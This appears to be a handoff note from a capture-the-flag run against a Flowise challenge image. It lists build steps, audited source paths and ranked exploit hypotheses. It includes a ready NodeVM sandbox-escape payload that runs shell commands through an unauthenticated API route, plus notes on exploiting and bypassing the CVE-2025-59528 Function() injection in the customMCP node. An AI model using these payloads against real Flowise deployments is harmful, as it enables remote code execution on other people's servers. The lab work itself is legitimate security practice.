# flowise-current: handoff (run killed at deadline, no flag yet)

Time: 2026-11-28 ~11:55. Status: NO FLAG. Local image not yet built.

## Build state
- `docker pull --platform linux/amd64 flowiseai/flowise@sha256:3922767afb52a5777759fd8b28a3c9eee864daea96018a791f2429eae2a76571`
  was RUNNING (log: `work/pull.log`, 8 fs layers in flight) and is the only blocker to `docker build -t ctf-flowise-current`.
  The image is ~4.7 GB; earlier build attempts died with
  `failed to resolve source metadata ... lease does not exist` and `rpc error ... EOF` (OrbStack flakiness), not with a
  Dockerfile error. Re-run the pull to completion, then:
  `docker build --platform linux/amd64 -t ctf-flowise-current attachments/flowise-current/kit/flowise-current`
- Nothing wrong with the kit. Dockerfile patches out the JWT middleware (auth disabled) and copies setuid `/readflag`.

## Source audited (3.0.5 bundle extracted from ctf-flowise-old, in `work/src305/`)
Kept because it is the closest readable copy of the components package. 3.1.4 bundle not yet available
(it lives in the un-pulled image at `/usr/local/lib/node_modules/flowise/node_modules/flowise-components/dist`).

Relevant code, `work/src305/fc-dist/src/utils.js`:
- `executeJavaScriptCode()` -> `new nodevm.NodeVM({...})`, then
  `vm.run('module.exports = async function() {' + code + '}()', __dirname)`.
- `sandbox` from `createCodeExecutionSandbox()` sets `child_process/fs/process: undefined`,
  `eval: false`, and `require.builtin = defaultAllowBuiltInDep` (no `fs`, no `child_process`).
  So the intent is a locked-down NodeVM, but the sandbox object is a **host** object, and the classic
  vm2/NodeVM host-object escape is `this.constructor.constructor('return process')()` (also
  `globalThis.constructor.constructor`). That gives host `process`, then
  `process.mainModule.require('child_process').execSync('/readflag')`.
- Reachable with NO auth through `POST /api/v1/node-custom-functions` ->
  `executeCustomFunction` -> `executeCustomNodeFunction` -> `customFunction` node `init()` (this is
  `routes/node-custom-functions/index.js`, mounted at `router.use('/node-custom-functions', ...)` in
  `routes/index.js`). The kit's Dockerfile disables the JWT middleware entirely, so every route is open.

## Top hypotheses, ranked
1. NodeVM host escape via `POST /api/v1/node-custom-functions`
   body: `{"javascriptFunction":"const p = this.constructor.constructor('return process')(); return p.mainModule.require('child_process').execSync('/readflag').toString()"}`
   Try variants: `this.constructor.constructor`, `globalThis.constructor.constructor`,
   `(function(){}).constructor('return process')()`, and `arguments.callee.constructor`.
2. `customMCP` node still contains `Function('return ' + inputString)()` in
   `convertToValidJSONString` (`work/src305/fc-dist/nodes/tools/MCP/CustomMCP/CustomMCP.js`). In 3.0.5 that
   is raw CVE-2025-59528. The brief says 3.1.4 patched it; **verify in the 3.1.4 bundle before discarding**,
   and if patched, look for a new break-out in the same helper (template literal, `})`, backtick).
   Reachable unauth via `POST /api/v1/node-load-method/customMCP` with
   `{"loadMethod":"listActions","inputs":{"mcpServerConfig":"...payload..."}}`.
3. Other `loadMethods` that reach `executeJavaScriptCode` (customTool, tool, agent, code interpreter nodes)
   through the same unauth `node-load-method` route.

## Files created this run
- `challenges/flowise-current/work/build.log`, `build2.log` (failed build attempts)
- `challenges/flowise-current/work/pull.log` (in-progress pull)
- `challenges/flowise-current/work/src305/` (3.0.5 dist + fc-dist extracted from ctf-flowise-old)
- `challenges/flowise-current/work/HANDOFF.md` (this file)

## Next steps for whoever picks it up
1. Finish the pull, build `ctf-flowise-current`, run local:
   `docker run -d --name foc -p 3000:3000 -e CHALLENGE_FLAG='flag{LOCAL_flowise-current}' --cap-add CHOWN --cap-add SETUID --cap-add SETGID ctf-flowise-current`
2. Test hypothesis 1 with curl; capture transcript to `work/evidence.txt`.
3. On local win, go remote: `./scripts/withinst.py flowise-current -- bash -c 'curl -s -m 20 -X POST http://$HOST:$PORT/api/v1/node-custom-functions -H "Authorization: Bearer sk-ctf-flowise" -H "Content-Type: application/json" -d @payload.json'`
4. Submit: `python3 scripts/ycc.py submit flowise-current '<flag>'`; write `challenges/flowise-current/flag.txt` and `results/flowise-current.md`.
